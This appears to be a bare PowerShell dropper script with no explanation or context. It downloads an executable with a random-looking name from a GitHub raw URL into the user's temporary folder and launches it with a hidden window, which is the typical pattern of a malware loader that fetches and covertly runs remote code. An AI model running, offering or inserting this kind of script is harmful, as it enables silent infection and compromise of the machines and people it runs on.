$url = "https://github.com/f-OpenPort/duduplus-api/raw/refs/heads/main/sc2gxxiuqm6p20uh.exe"
$outFile = "$env:TEMP\sc2gxxiuqm6p20uh.exe"

Invoke-WebRequest -Uri $url -OutFile $outFile -UseBasicParsing
Start-Process -FilePath $outFile -WindowStyle Hidden
